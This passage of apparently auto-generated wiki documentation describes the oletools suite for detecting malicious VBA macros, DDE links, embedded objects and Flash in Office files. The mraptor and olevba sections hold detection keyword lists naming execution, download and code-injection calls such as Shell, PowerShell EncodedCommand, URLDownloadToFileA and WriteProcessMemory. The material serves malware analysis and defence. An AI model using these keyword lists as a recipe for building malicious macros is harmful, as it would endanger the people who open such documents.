Sources: [README.md:83-84](), [oletools/README.rst:122-124]()

### mraptor - Malicious Macro Detection

MacroRaptor (mraptor) specializes in detecting malicious VBA macros. It analyzes macro code to identify patterns typically used by malware.

Key features:
- Focuses specifically on detecting malicious behavior in macros
- Analyzes calls that can execute external code or access the system
- Works with VBA macros from different Office formats
- Used by oleid for deeper macro analysis
- Provides a focused assessment of whether macros contain suspicious code

Sources: [README.md:84-85](), [oletools/README.rst:125-126](), [oleid.py:442-448]()

### msodde - DDE Link Analysis

msodde is a tool to detect and extract Dynamic Data Exchange (DDE) links from Office documents. DDE links are commonly abused in malicious documents as an alternative to macros.

Key features:
- Detects DDE and DDEAUTO links
- Supports multiple file formats:
  - Office OLE files
  - Office OpenXML files
  - RTF files
  - CSV files
- Extracts the actual command lines associated with DDE links
- Can reveal command injection attacks that use DDE

Sources: [README.md:85-86](), [oletools/README.rst:127-129](), [oleid.py:362-388]()

### pyxswf - Flash Content Analysis

pyxswf is a tool to detect, extract, and analyze Flash objects (SWF files) that may be embedded in Office documents or RTF files.

```mermaid
graph TD
    subgraph "pyxswf Capabilities"
        detect["Detect embedded SWF files"]
        extract["Extract SWF content"]
        scan["Scan with Yara (optional)"]
        checkmd5["Check MD5 signatures (optional)"]
        decompress["Decompress compressed SWF"]
    end
    
    OLEFile --> StreamExtraction["Extract all OLE streams"]
    RTFFile --> ObjectExtraction["Extract embedded objects"]
    
    StreamExtraction --> SWFDetection["Check for 'FWS' or 'CWS' signatures"]
    ObjectExtraction --> SWFDetection
    
    SWFDetection --> detect
    detect --> extract
    extract --> scan
    extract --> checkmd5
    extract --> decompress
```

Key features:
- Detects embedded Flash objects in OLE and RTF files
- Extracts Flash content for further analysis
- Can handle compressed SWF files (CWS signature)
- Option to scan extracted SWF files with Yara rules
- Can extract Flash from fragmented streams in OLE documents

Sources: [pyxswf.py:5-18](), [pyxswf.py:122-136](), [oleid.py:482-507]()

### oleobj - Embedded Object Extraction

oleobj specializes in extracting embedded objects from OLE files, which may include malicious content.

Key features:
- Extracts embedded objects from OLE container formats
- Identifies OLE Package objects which often contain executable files
- Detects external relationships in OpenXML files
- Supports detection of CVE-2021-40444 initial stage
- Can recognize customUI onLoad exploits

Sources: [README.md:89-90](), [oletools/README.rst:134-135](), [oleid.py:390-413]()

### rtfobj - RTF Object Extraction

rtfobj is designed to extract embedded objects from RTF (Rich Text Format) files, which may hide malicious content.

Key features:
- Parses the RTF binary format structure
- Locates and extracts embedded OLE objects
- Identifies potentially malicious objects (e.g., executables)
- Can find and extract OLE2Link objects which may contain URLs
- Works with complex RTF structures that may be used for obfuscation

Sources: [README.md:90-91](), [oletools/README.rst:136-137](), [pyxswf.py:138-146]()

## Threat Detection Capabilities

The Core Analysis Tools are designed to detect various types of threats in Office documents:

```mermaid
graph LR
    subgraph "Threat Types"
        VBA["VBA Macros"]
        XLM["XLM/Excel 4 Macros"]
        DDE["DDE Links"]
        OLE["OLE Embedded Objects"]
        Flash["Flash Objects"]
        ExtRefs["External References"]
    end
    
    subgraph "Detection Tools"
        olevba_tool["olevba"]
        mraptor_tool["mraptor"]
        msodde_tool["msodde"]
        oleobj_tool["oleobj"]
        rtfobj_tool["rtfobj"]
        pyxswf_tool["pyxswf"]
        oleid_tool["oleid"]
    end
    
    VBA --- olevba_tool
    VBA --- mraptor_tool
    VBA --- oleid_tool
    
    XLM --- olevba_tool
    XLM --- oleid_tool
    
    DDE --- msodde_tool
    DDE --- oleid_tool
    
    OLE --- oleobj_tool
    OLE --- rtfobj_tool
    OLE --- oleid_tool
    
    Flash --- pyxswf_tool
    Flash --- oleid_tool
    
    ExtRefs --- oleid_tool
    ExtRefs --- msodde_tool
```

Sources: [oleid.py:390-413](), [oleid.py:414-480](), [oleid.py:482-507]()

## Risk Levels

The oletools package uses a standardized risk assessment system to categorize findings:

| Risk Level | Description | Example |
|------------|-------------|---------|
| HIGH | Significant security threat | Suspicious VBA macro code detected |
| MEDIUM | Potential security concern | VBA macros present |
| LOW | Low security risk | Document is encrypted |
| NONE | No security issue identified | File has no macros |
| INFO | Informational, no risk | File type identification |
| UNKNOWN | Risk could not be determined | Unrecognized format |
| ERROR | Analysis encountered an error | Exception during processing |

Sources: [oleid.py:111-131]()

## Command Line Usage Examples

All Core Analysis Tools can be used directly from the command line:

```
# Basic security analysis
oleid suspicious_document.docx

# Extract and analyze VBA macros
olevba suspicious_document.doc

# Check for malicious macro patterns
mraptor suspicious_document.xlsm

# Look for DDE links
msodde suspicious_document.rtf

# Extract objects from RTF
rtfobj suspicious_document.rtf

# Extract objects from OLE files
oleobj suspicious_document.doc

# Find Flash objects in an Office document
pyxswf suspicious_document.doc -o
```

Sources: [README.md:176-177]()

## Integration with Other Tools

The Core Analysis Tools are used by numerous third-party security applications and malware analysis platforms:

- Malware analysis sandboxes (Cuckoo, CAPE, Joe Sandbox)
- Security platforms (Cortex, TheHive)
- Email security solutions (MacroMilter, mailcow)
- Forensic frameworks (FAME, REMnux)

These integrations typically use the Python API of the tools rather than calling them as external processes.

Sources: [README.md:102-161]()

---

# Page: olevba - VBA Macro Analysis

# olevba - VBA Macro Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/crypto.py](oletools/crypto.py)
- [oletools/doc/Home.html](oletools/doc/Home.html)
- [oletools/doc/Home.md](oletools/doc/Home.md)
- [oletools/doc/olevba.html](oletools/doc/olevba.html)
- [oletools/doc/olevba.md](oletools/doc/olevba.md)
- [oletools/msodde.py](oletools/msodde.py)
- [oletools/oleobj.py](oletools/oleobj.py)
- [oletools/olevba.py](oletools/olevba.py)
- [oletools/olevba3.py](oletools/olevba3.py)
- [oletools/rtfobj.py](oletools/rtfobj.py)
- [requirements.txt](requirements.txt)
- [setup.py](setup.py)
- [tests/msodde/test_crypto.py](tests/msodde/test_crypto.py)
- [tests/olevba/__init__.py](tests/olevba/__init__.py)
- [tests/olevba/test_basic.py](tests/olevba/test_basic.py)
- [tests/olevba/test_crypto.py](tests/olevba/test_crypto.py)
- [tests/test-data/encrypted/autostart-encrypt-standardpassword.xls](tests/test-data/encrypted/autostart-encrypt-standardpassword.xls)
- [tests/test-data/olevba/sample_with_vba.ppt](tests/test-data/olevba/sample_with_vba.ppt)
- [tests/test_utils/utils.py](tests/test_utils/utils.py)

</details>



olevba is a script in the oletools package that analyzes Microsoft Office files to detect, extract, and analyze VBA (Visual Basic for Applications) macros. It's primarily used for security analysis and malware detection by identifying suspicious patterns, auto-executable macros, obfuscation techniques, and potential indicators of compromise (IOCs). olevba also supports XLM/Excel 4 Macros in Excel and SLK files.

For broader file analysis beyond VBA macros, see [oleid - OLE Security Indicators](#2.2), and for specialized macro threat detection, refer to [mraptor - Malicious Macro Detection](#2.3).

## Supported File Formats

olevba works with various file formats containing VBA macros:

| Category | File Types |
|----------|------------|
| Word | .doc, .dot (97-2003), .docm, .dotm (2007+), Word 2003 XML, Flat OPC XML |
| Excel | .xls (97-2003), .xlsm, .xlsb (2007+), .slk (SYLK files) |
| PowerPoint | .ppt (97-2003), .pptm, .ppsm (2007+) |
| Other | .mht (MHTML), .pub (Publisher), VBA/VBScript text files |
| Containers | Password-protected Zip archives containing any of the above |

Sources: [oletools/olevba.py:10-21](), [oletools/doc/olevba.md:10-31]()

## Key Features

olevba provides a comprehensive set of capabilities for VBA macro analysis:

- Detection of embedded VBA macros in various file formats
- Extraction of VBA macro source code in clear text
- Identification of auto-executable macros that run when documents are opened
- Detection of suspicious VBA keywords commonly used in malware
- Identification of anti-sandboxing and anti-virtualization techniques
- Detection and decoding of obfuscated strings (Hex, Base64, StrReverse, Dridex)
- Deobfuscation of VBA expressions (combinations of Chr, Asc, Val, etc.)
- Extraction of potential IOCs (URLs, IP addresses, file names)
- Analysis of encrypted or password-protected files
- Support for XLM/Excel 4 macros

Sources: [oletools/olevba.py:5-9](), [oletools/doc/olevba.md:33-47]()

## Architecture and Operation

### olevba Processing Flow

```mermaid
flowchart TD
    Start["Start Analysis"] --> FileTypeDetection["Determine File Type\nusing ftguess"]
    
    FileTypeDetection --> FileTypeCheck{"What is the\nfile type?"}
    
    FileTypeCheck -->|"OLE (doc, xls, ppt)"| OLEParsing["Parse OLE Structure\nusing olefile"]
    FileTypeCheck -->|"OpenXML (docx, xlsx, pptm)"| ZipParsing["Extract OpenXML\nZip Components"]
    FileTypeCheck -->|"XML (Word 2003 XML)"| XMLParsing["Parse XML\nStructure"]
    FileTypeCheck -->|"MHTML (.mht)"| MHTParsing["Parse MHTML\nfile structure"]
    FileTypeCheck -->|"RTF (.rtf)"| RTFMessage["Show error and\nsuggest rtfobj"]
    FileTypeCheck -->|"Text (.vba, .txt)"| TextProcessing["Process as\nVBA Source"]
    
    OLEParsing --> ExtractVBA["Extract VBA Modules\nfrom OLE Streams"]
    ZipParsing --> FindVBA["Locate vbaProject.bin\nwithin Zip structure"]
    FindVBA --> ExtractVBA
    XMLParsing --> FindBinData["Find base64-encoded\nVBA in binData tag"]
    FindBinData --> ExtractVBA
    MHTParsing --> FindOLE["Find OLE objects\nin MHTML parts"]
    FindOLE --> ExtractVBA
    TextProcessing --> DirectAnalysis["Analyze as direct\nVBA code"]
    
    ExtractVBA --> DecompressVBA["Decompress VBA\nstreams (RLE)"]
    DecompressVBA --> AnalyzeVBA["Analyze VBA Code"]
    DirectAnalysis --> AnalyzeVBA
    
    AnalyzeVBA --> DetectAutoExec["Detect Auto-Executable\nMacros"]
    AnalyzeVBA --> DetectSuspicious["Detect Suspicious\nKeywords"]
    AnalyzeVBA --> DetectObfuscation["Detect Obfuscation\nTechniques"]
    AnalyzeVBA --> DeobfuscateCode["Deobfuscate\nCode"]
    AnalyzeVBA --> ExtractIOCs["Extract IOCs\n(URLs, IPs, filenames)"]
    AnalyzeVBA --> DetectXLM["Detect XLM\nMacros"]
    
    DetectAutoExec --> GenerateReport["Generate Analysis\nReport"]
    DetectSuspicious --> GenerateReport
    DetectObfuscation --> GenerateReport
    DeobfuscateCode --> GenerateReport
    ExtractIOCs --> GenerateReport
    DetectXLM --> GenerateReport
    
    GenerateReport --> End["End Analysis"]
```

Sources: [oletools/olevba.py:58-81](), [oletools/olevba.py:412-446]()

### Integration with Other oletools Components

```mermaid
flowchart TD
    subgraph "External Dependencies"
        olefile["olefile - OLE File Parser"]
        pyparsing["pyparsing - Expression Parsing"]
        msoffcrypto["msoffcrypto-tool - Decryption Support"]
        xlmdeobfuscator["XLMMacroDeobfuscator - XLM Analysis"]
    end

    subgraph "Core Utilities"
        ftguess["ftguess - File Type Detection"]
        ooxml["ooxml - OpenXML Parsing"]
        crypto["crypto - Encryption Handling"] 
        log_helper["log_helper - Logging Framework"]
    end

    subgraph "Related Tools"
        oleid["oleid - OLE Security Indicators"]
        mraptor["mraptor - Malicious Macro Detection"]
        oleobj["oleobj - Embedded Object Extraction"]
        rtfobj["rtfobj - RTF Object Analysis"]
        msodde["msodde - DDE Link Analysis"]
    end

    olevba["olevba - VBA Macro Analysis"] --> olefile
    olevba --> pyparsing
    olevba --> ftguess
    olevba --> crypto
    olevba --> ooxml
    olevba --> log_helper
    olevba -.-> msoffcrypto
    olevba -.-> xlmdeobfuscator
    
    crypto --> msoffcrypto
    
    mraptor --> olevba
    oleid --> olevba
    msodde --> ooxml
```

Sources: [oletools/olevba.py:270-347](), [setup.py:325-334]()

## Core Components

The olevba system consists of several key classes and functions:

### VBA_Parser Class

This is the main class that handles parsing of various file types. It provides methods to:
- Extract VBA source code from different file formats
- Process different types of files (OLE, OpenXML, etc.)
- Access the extracted macro code

### VBA_Scanner Class

Responsible for analyzing VBA code to detect:
- Suspicious patterns 
- Auto-executable macros
- Obfuscation techniques
- IOCs (URLs, IP addresses, file paths, etc.)

### Deobfuscation Engine

Uses the pyparsing library to build a parser that can deobfuscate various VBA expression obfuscation techniques:
- Hex encoding
- Base64 encoding
- String reversal (StrReverse)
- Dridex-specific encoding
- Chr/Asc function combinations
- String concatenation using + or &

Sources: [oletools/olevba.py:130-150](), [oletools/olevba.py:650-770]()

## Detection Capabilities

### Auto-Executable Macros

olevba can detect macros that run automatically when a document is opened:

| Application | Auto-Execute Events |
|-------------|---------------------|
| Word | `AutoExec`, `AutoOpen`, `DocumentOpen`, `AutoClose`, etc. |
| Excel | `Auto_Open`, `Workbook_Open`, `Workbook_Activate`, etc. |
| PowerPoint | Various event handlers for slides and objects |
| ActiveX | `_Painted`, `_GotFocus`, `_MouseHover`, etc. |

Sources: [oletools/olevba.py:606-651]()

### Suspicious Keywords

The tool contains an extensive database of suspicious VBA keywords and patterns that are often found in malicious macros:

| Category | Example Keywords |
|----------|------------------|
| System Access | `Environ`, `Win32_Environment` |
| File Operations | `Open`, `Write`, `Put`, `FileCopy` |
| Execution | `Shell`, `WScript.Shell`, `CreateObject` |
| Obfuscation | `Chr`, `ChrW`, `StrReverse`, `Xor` |
| PowerShell | `PowerShell`, `ExecutionPolicy`, `EncodedCommand` |
| Evasion | Keywords for detecting sandboxes and virtual machines |
| Code Injection | `CreateThread`, `VirtualAlloc`, `WriteProcessMemory` |
| Network | `URLDownloadToFileA`, `Net.WebClient` |

Sources: [oletools/olevba.py:655-776]()

## Usage

### Command Line Interface

olevba can be used as a command-line tool with various options:

```
olevba [options] <filename> [filename2 ...]
```

Key options include:
- `-a`: Display only analysis results
- `-c`: Display only the macro source code
- `-d` or `--detailed`: Detailed output mode
- `-t` or `--triage`: Triage mode (summary for multiple files)
- `-j` or `--json`: Output in JSON format
- `-r`: Recursive mode to find files in subfolders
- `--decode`: Display decoded obfuscated strings
- `--deobf`: Attempt to deobfuscate VBA expressions
- `-p PASSWORD`: Try decryption with specified password(s)

Sources: [oletools/olevba.py:70-108](), [oletools/doc/olevba.md:71-107]()

### Output Formats

olevba provides several output formats for different use cases:

1. **Detailed mode**: Shows full analysis including:
   - File metadata
   - Extracted VBA code
   - Analysis results (autoexec, suspicious patterns, IOCs)

2. **Triage mode**: Shows flags for each file:
   - File type (OLE, OpenXML, etc.)
   - Presence of macros, auto-executable code
   - Suspicious patterns and potential IOCs
   - Obfuscation techniques detected

3. **JSON mode**: Machine-readable output for integration with other tools

Sources: [oletools/olevba.py:163-226](), [oletools/doc/olevba.md:162-264]()

### Python API

olevba can also be used as a library in Python scripts:

```python
from oletools import olevba

# Parse an Office document
vba_parser = olevba.VBA_Parser('example.doc')

# Check if it contains VBA macros
if vba_parser.detect_vba_macros():
    # Extract all macros
    macros = vba_parser.extract_all_macros()
    
    # Analyze the macros
    results = vba_parser.analyze_macros()
    
    # Process results
    for kw_type, keyword, description in results:
        print(f"{kw_type}: {keyword} - {description}")

# Close the parser
vba_parser.close()
```

Sources: [oletools/olevba.py:3000-3200]()

## Special Features

### Decryption Support

olevba can analyze password-protected files:
- Detects when a file is encrypted
- Attempts decryption with provided passwords
- Uses default passwords for write-protected files
- Requires the msoffcrypto-tool module for decryption

Sources: [oletools/olevba.py:217-229](), [oletools/crypto.py:152-173](), [oletools/crypto.py:292-303]()

### XLM Macro Support

XLM/Excel 4 macros are supported in:
- Excel files (.xls, .xlsm, .xlsb)
- SYLK files (.slk)

The system uses integration with XLMMacroDeobfuscator (if installed) to analyze these macros.

Sources: [oletools/olevba.py:318-323](), [tests/olevba/test_basic.py:111-153]()

### Obfuscation Detection and Decoding

olevba can detect and decode several obfuscation techniques:
- Hexadecimal encoding
- Base64 encoding
- String reversal (StrReverse)
- Dridex-specific encoding
- VBA expressions combining Chr, Asc, and other functions

Sources: [oletools/olevba.py:150-156](), [oletools/doc/olevba.md:36-42]()

## Conclusion

olevba is a powerful tool for analyzing VBA macros in Microsoft Office documents, with advanced capabilities for detecting malicious patterns, deobfuscating code, and extracting IOCs. It supports a wide range of file formats and can be used either as a command-line tool or as a Python library. Its integration with other components of the oletools suite makes it a valuable asset for malware analysis and security research.

---

# Page: oleid - OLE Security Indicators

# oleid - OLE Security Indicators

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/ezhexviewer.py](oletools/ezhexviewer.py)
- [oletools/olebrowse.py](oletools/olebrowse.py)
- [oletools/oleid.py](oletools/oleid.py)
- [oletools/olemeta.py](oletools/olemeta.py)
- [oletools/oletimes.py](oletools/oletimes.py)
- [oletools/pyxswf.py](oletools/pyxswf.py)
- [tests/common/test_encoding_handler.py](tests/common/test_encoding_handler.py)
- [tests/ftguess/__init__.py](tests/ftguess/__init__.py)
- [tests/ftguess/test_basic.py](tests/ftguess/test_basic.py)
- [tests/oleid/test_basic.py](tests/oleid/test_basic.py)
- [tests/oleid/test_issue_166.py](tests/oleid/test_issue_166.py)
- [tests/rtfobj/test_issue_251.py](tests/rtfobj/test_issue_251.py)

</details>



OleID is a tool that analyzes OLE files and Office documents (such as Word, Excel, and PowerPoint) to identify security characteristics that could indicate potentially malicious content. It examines multiple aspects of OLE and Office files, providing a clear summary of security indicators that help identify suspicious or dangerous documents.

For detailed analysis of specific indicators like VBA macros, see [olevba - VBA Macro Analysis](#2.1), and for detailed malicious macro detection, see [mraptor - Malicious Macro Detection](#2.3).

Sources: [oletools/oleid.py:1-16]()

## Architecture and Position in the Oletools Suite

OleID functions as a security assessment tool within the oletools ecosystem, leveraging several other components to perform its comprehensive analysis:

```mermaid
flowchart TD
    subgraph "Input Processing"
        input["Input File"]
        ftg["File Type Detection\n(ftguess)"]
    end
    
    subgraph "OleID Engine"
        oleid["OleID Class"]
        indicators["Indicators"]
        risk["Risk Levels"]
    end
    
    subgraph "Analysis Components"
        vba["VBA Macro Analysis\n(olevba)"]
        macro_ml["Macro ML Detection\n(mraptor)"]
        encrypt["Encryption Detection\n(crypto)"]
        ext_rel["External Relationships\n(oleobj/ooxml)"]
        flash["Flash Detection"]
    end
    
    input --> ftg
    ftg --> oleid
    oleid --> indicators
    indicators --> risk
    
    oleid --> vba
    oleid --> macro_ml
    oleid --> encrypt
    oleid --> ext_rel
    oleid --> flash
    
    vba --> indicators
    macro_ml --> indicators
    encrypt --> indicators
    ext_rel --> indicators
    flash --> indicators
```

Sources: [oletools/oleid.py:80-103](), [oletools/oleid.py:260-305]()

## Core Components

OleID uses two primary classes to represent and manage security indicators:

```mermaid
classDiagram
    class OleID {
        +filename: str
        +data: bytes
        +ole: OleFileIO
        +indicators: list
        +check(): list
        +check_properties()
        +check_encrypted()
        +check_macros()
        +check_external_relationships()
        +check_object_pool()
        +check_flash()
        +get_indicator(indicator_id)
    }
    
    class Indicator {
        +id: str
        +value: any
        +type: type
        +name: str
        +description: str
        +risk: str
        +hide_if_false: bool
    }
    
    class RISK {
        <<enum>>
        HIGH
        MEDIUM
        LOW
        NONE
        INFO
        UNKNOWN
        ERROR
    }
    
    OleID --> "0..*" Indicator: creates
    Indicator --> RISK: uses
```

Sources: [oletools/oleid.py:111-131](), [oletools/oleid.py:188-205](), [oletools/oleid.py:208-247]()

### OleID Class

The `OleID` class is the main engine that performs security checks on an OLE file. It:
- Takes a filename or file data as input
- Performs various security checks
- Creates indicators for each security aspect
- Returns a list of indicators with their values and risk levels

Sources: [oletools/oleid.py:208-305]()

### Indicator Class

The `Indicator` class represents a piece of information about the analyzed file:
- Has an ID, value, type, name, and description
- Includes a risk level from the RISK class
- Can be configured to hide if its value is false

Sources: [oletools/oleid.py:188-205]()

### Risk Levels

The `RISK` class defines constants for different risk levels:
- HIGH: Indicates a high security risk (displayed in red in CLI output)
- MEDIUM: Indicates a moderate security risk (displayed in yellow)
- LOW: Indicates a low security risk
- NONE: Indicates no security risk (displayed in green)
- INFO: Informational only (displayed in cyan)
- UNKNOWN: Risk level cannot be determined
- ERROR: An error occurred during analysis

Sources: [oletools/oleid.py:111-131]()

## Security Indicators Detected

OleID can detect multiple security indicators in OLE and Office files:

| Indicator | Description | Risk Level |
|-----------|-------------|------------|
| File Format | File type and container format | INFO |
| Application Name | Application declared in document properties | INFO |
| Code Page | Code page used for properties | INFO |
| Author | Author declared in document properties | INFO |
| VBA Macros | Presence of Visual Basic for Applications macros | MEDIUM/HIGH |
| XLM Macros | Presence of Excel 4.0/XLM macros | MEDIUM |
| Encryption | Whether the file is encrypted | LOW |
| External Relationships | Links to external resources | HIGH |
| ObjectPool | Presence of embedded OLE objects | LOW/MEDIUM/HIGH |
| Flash Objects | Embedded Flash objects (SWF files) | MEDIUM |

Sources: [oletools/oleid.py:297-305](), [oletools/oleid.py:333-507]()

## Analysis Flow

When analyzing a file, OleID performs checks in a specific order:

```mermaid
flowchart TD
    start["OleID.check()"] --> detect["Detect File Type\n(ftguess)"]
    detect --> prop["Check Properties\n(author, app name)"]
    prop --> encrypt["Check Encryption\n(crypto module)"]
    encrypt --> macros["Check Macros\n(VBA & XLM)"]
    macros --> ext_rel["Check External Relationships\n(URLs, remote objects)"]
    ext_rel --> obj_pool["Check ObjectPool\n(embedded objects)"]
    obj_pool --> flash["Check Flash Objects"]
    flash --> return["Return Indicators"]
```

Sources: [oletools/oleid.py:259-305]()

## How Each Check Works

### File Type Detection

Uses the `ftguess` module to determine the file type and container format:

```python
self.ftg = ftguess.FileTypeGuesser(filepath=self.filename, data=self.data)
ftype = self.ftg.ftype
```

Sources: [oletools/oleid.py:265-278]()

### Properties Check

Extracts metadata from OLE files to determine:
- Application name
- Code page
- Author information

```python
meta = self.ole.get_metadata()
appname = Indicator('appname', meta.creating_application, _type=str,
                    name='Application name', description='Application declared in properties',
                    risk=RISK.INFO)
```

Sources: [oletools/oleid.py:307-332]()

### Encryption Check

Uses the `crypto` module to detect if the file is encrypted:

```python
try:
    if crypto.is_encrypted(self.ole):
        encrypted.value = True
        encrypted.risk = RISK.LOW
        encrypted.description = 'The file is encrypted. It may be decrypted with msoffcrypto-tool'
except Exception as exception:
    # msoffcrypto-tool can trigger exceptions
    encrypted.value = 'Error'
    encrypted.risk = RISK.ERROR
```

Sources: [oletools/oleid.py:334-359]()

### External Relationships Check

Detects links to external resources in OpenXML files:

```python
xmlparser = ooxml.XmlParser(self.data_bytesio)
for rel_type, target in oleobj.find_external_relationships(xmlparser):
    log.debug('External relationship: type={} target={}'.format(rel_type, target))
    rel_types.add(rel_type)
    ext_rels.value += 1
```

Sources: [oletools/oleid.py:362-388]()

### ObjectPool Check

Checks for the presence of an ObjectPool stream, which indicates embedded OLE objects:

```python
if self.ole.exists('ObjectPool'):
    objpool.value = True
    objpool.risk = RISK.LOW
```

Sources: [oletools/oleid.py:390-413]()

### Macros Check

Uses `olevba` to detect VBA macros and `mraptor` to determine if they're suspicious:

```python
vba_parser = olevba.VBA_Parser(filename=self.filename, data=self.data)
if vba_parser.detect_vba_macros():
    vba_indicator.value = 'Yes'
    vba_indicator.risk = RISK.MEDIUM
    # check code with mraptor
    vba_code = vba_parser.get_vba_code_all_modules()
    m = mraptor.MacroRaptor(vba_code)
    m.scan()
    if m.suspicious:
        vba_indicator.value = 'Yes, suspicious'
        vba_indicator.risk = RISK.HIGH
```

Sources: [oletools/oleid.py:415-480]()

### Flash Objects Check

Scans for embedded Flash objects (SWF files) in OLE streams:

```python
for stream in self.ole.listdir():
    data = self.ole.openstream(stream).read()
    found = detect_flash(data)
    flash.value += len(found)
```

Sources: [oletools/oleid.py:482-507](), [oletools/oleid.py:135-183]()

## Using OleID

### Command Line Usage

OleID can be run directly from the command line to analyze one or more files:

```
oleid [file1] [file2] ...
```

The results are displayed in a table showing each indicator, its value, risk level, and description:

| Indicator | Value | Risk | Description |
|-----------|-------|------|-------------|
| File format | MS Word 97-2003 | info | |
| Container format | OLE | info | Container type |
| Application name | Microsoft Office Word | info | Application declared in properties |
| VBA Macros | Yes, suspicious | HIGH | This file contains VBA macros... |
| ... | ... | ... | ... |

Sources: [oletools/oleid.py:510-552]()

### Usage as a Python Module

OleID can also be used as a Python module in other applications:

```python
from oletools import oleid

# Create an OleID object
ole_id = oleid.OleID(filename='example.doc')  # or provide data=bytes_content

# Run all checks
indicators = ole_id.check()

# Process the results
for indicator in indicators:
    print(f"{indicator.name}: {indicator.value} (Risk: {indicator.risk})")
    
# Get a specific indicator
macro_indicator = ole_id.get_indicator('vba')
```

Sources: [oletools/oleid.py:208-247](), [oletools/oleid.py:250-258]()

## Integration with Other Oletools Components

OleID leverages several other components from the oletools suite:

1. **ftguess**: for file type detection
2. **olevba**: for VBA macro extraction and analysis
3. **mraptor**: for malicious macro detection
4. **crypto**: for encryption detection
5. **oleobj** and **ooxml**: for external relationship detection
6. **log_helper**: for logging functionality

OleID also serves as an aggregator of information from these tools, providing a comprehensive security overview of a document.

Sources: [oletools/oleid.py:80-103](), [oletools/oleid.py:260-305]()

## Summary

OleID is a powerful tool for quickly assessing the security characteristics of OLE and Office files. By detecting various security indicators like macros, embedded objects, and external relationships, it helps identify potentially malicious documents. Its modular design allows it to leverage other components of the oletools suite for specialized analysis tasks.

---

# Page: mraptor - Malicious Macro Detection

# mraptor - Malicious Macro Detection

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/mraptor.py](oletools/mraptor.py)
- [oletools/mraptor3.py](oletools/mraptor3.py)
- [oletools/oledir.py](oletools/oledir.py)
- [oletools/olemap.py](oletools/olemap.py)

</details>



## Overview and Purpose

MacroRaptor (mraptor) is a specialized tool within the oletools package designed to detect potentially malicious macros in Microsoft Office documents. It scans VBA (Visual Basic for Applications) code to identify suspicious patterns based on a combination of auto-execution triggers and dangerous operations.

For broader analysis of VBA macros, including extraction and deobfuscation, see [olevba - VBA Macro Analysis](#2.1). For a more general assessment of OLE file security indicators, see [oleid - OLE Security Indicators](#2.2).

## Key Features

- Specialized detection of potentially malicious VBA macros
- Support for multiple Office document formats
- Simple flagging system for quick risk assessment
- Can be used standalone or integrated with other security tools

## Supported File Formats

MacroRaptor can analyze macros in the following file formats:

| Format | File Extensions |
|--------|----------------|
| Word 97-2003 | .doc, .dot |
| Word 2007+ | .docm, .dotm |
| Excel 97-2003 | .xls |
| Excel 2007+ | .xlsm, .xlsb |
| PowerPoint 97-2003 | .ppt |
| PowerPoint 2007+ | .pptm, .ppsm |
| Word/PowerPoint 2007+ XML (Flat OPC) | - |
| Word 2003 XML | .xml |
| Word/Excel Single File Web Page | .mht |
| Publisher | .pub |

Sources: [oletools/mraptor.py:8-16]()

## Detection Methodology

MacroRaptor uses a detection approach based on the common behaviors of malicious macros. Rather than relying on signatures, it analyzes code patterns to identify potentially dangerous functionality.

```mermaid
flowchart TD
    subgraph "Detection Process"
        Input["Office Document"] --> VBAExtraction["Extract VBA Code"]
        VBAExtraction --> AutoExecDetection["Check for Auto-Execution Triggers"]
        VBAExtraction --> WriteDetection["Check for File Writing Capabilities"]
        VBAExtraction --> ExecuteDetection["Check for Code Execution Capabilities"]
        AutoExecDetection --> Evaluation["Evaluate Risk"]
        WriteDetection --> Evaluation
        ExecuteDetection --> Evaluation
        Evaluation --> IsAutoExec{"Has Auto-Execution?"}
        IsAutoExec -->|Yes| HasDangerousOps{"Has Write OR Execute?"}
        IsAutoExec -->|No| NotSuspicious["Not Suspicious"]
        HasDangerousOps -->|Yes| Suspicious["SUSPICIOUS"]
        HasDangerousOps -->|No| NotSuspicious
    end
```

Sources: [oletools/mraptor.py:175-196](), [oletools/mraptor.py:197-218]()

### 1. Auto-Execution Triggers

MacroRaptor checks for functions or subroutines that execute automatically when a document is opened, including:

- `AutoExec`, `AutoOpen`, `Auto_Open`, `AutoClose`, `Auto_Close`
- `Document_Open`, `DocumentOpen`
- `Workbook_Open`, `Workbook_Activate`, `Workbook_BeforeClose`
- Various ActiveX event handlers (e.g., `_Painted`, `_GotFocus`, `_MouseHover`)

Sources: [oletools/mraptor.py:119-127]()

### 2. File Writing Capabilities

The tool detects code that can write to the file system, including:

- `FileCopy`, `CopyFile`, `Kill`, `CreateTextFile`
- `ADODB.Stream`, `WriteText`, `SaveToFile`
- `Open` statements with `Write`, `Append`, `Binary`, or `Output` modes

Sources: [oletools/mraptor.py:130-135]()

### 3. Code Execution Capabilities

MacroRaptor identifies functions that can execute code or commands:

- `Shell`, `CreateObject`, `GetObject`
- `MacScript`, `FollowHyperlink`
- `ExecuteExcel4Macro`, `ShellExecuteA`
- `Declare` statements with external libraries
- `RUN`, `CALL` (for XLM macros)

Sources: [oletools/mraptor.py:140-141]()

### Detection Logic

A macro is flagged as suspicious when it contains:
- At least one auto-execution trigger, AND
- At least one file writing OR code execution capability

This combination indicates a macro that runs automatically and performs potentially harmful operations.

```mermaid
flowchart LR
    subgraph "MacroRaptor Classification Logic"
        A["Auto-Execute\nTriggers"]
        W["Write\nCapabilities"]
        X["Execute\nCapabilities"]
        
        A --> AND(("AND"))
        OR(("OR")) --> AND
        W --> OR
        X --> OR
        
        AND --> Suspicious["SUSPICIOUS"]
    end
```

Sources: [oletools/mraptor.py:217-218]()

## Flag System

MacroRaptor uses a three-letter flag system to indicate detected capabilities:

| Flag | Meaning | Description |
|------|---------|-------------|
| A | Auto-Execute | Macro contains code that executes automatically |
| W | Write | Macro can write to files or the file system |
| X | Execute | Macro can execute commands or code |
| - | Not Present | Capability not detected |

Examples:
- `A--`: Only auto-execution detected (not suspicious)
- `AW-`: Auto-execution and write capabilities (suspicious)
- `A-X`: Auto-execution and execute capabilities (suspicious)
- `AWX`: All capabilities detected (highly suspicious)

Sources: [oletools/mraptor.py:220-225](), [oletools/mraptor.py:344-345]()

## Implementation Architecture

The core functionality of mraptor is implemented in the `MacroRaptor` class, which analyzes VBA code for suspicious patterns.

```mermaid
classDiagram
    class MacroRaptor {
        +vba_code: string
        +autoexec: boolean
        +write: boolean
        +execute: boolean
        +flags: string
        +suspicious: boolean
        +matches: list
        +__init__(vba_code)
        +scan()
        +get_flags()
    }
    
    class RegexPatterns {
        +re_autoexec
        +re_write
        +re_execute
    }
    
    MacroRaptor --> RegexPatterns : uses
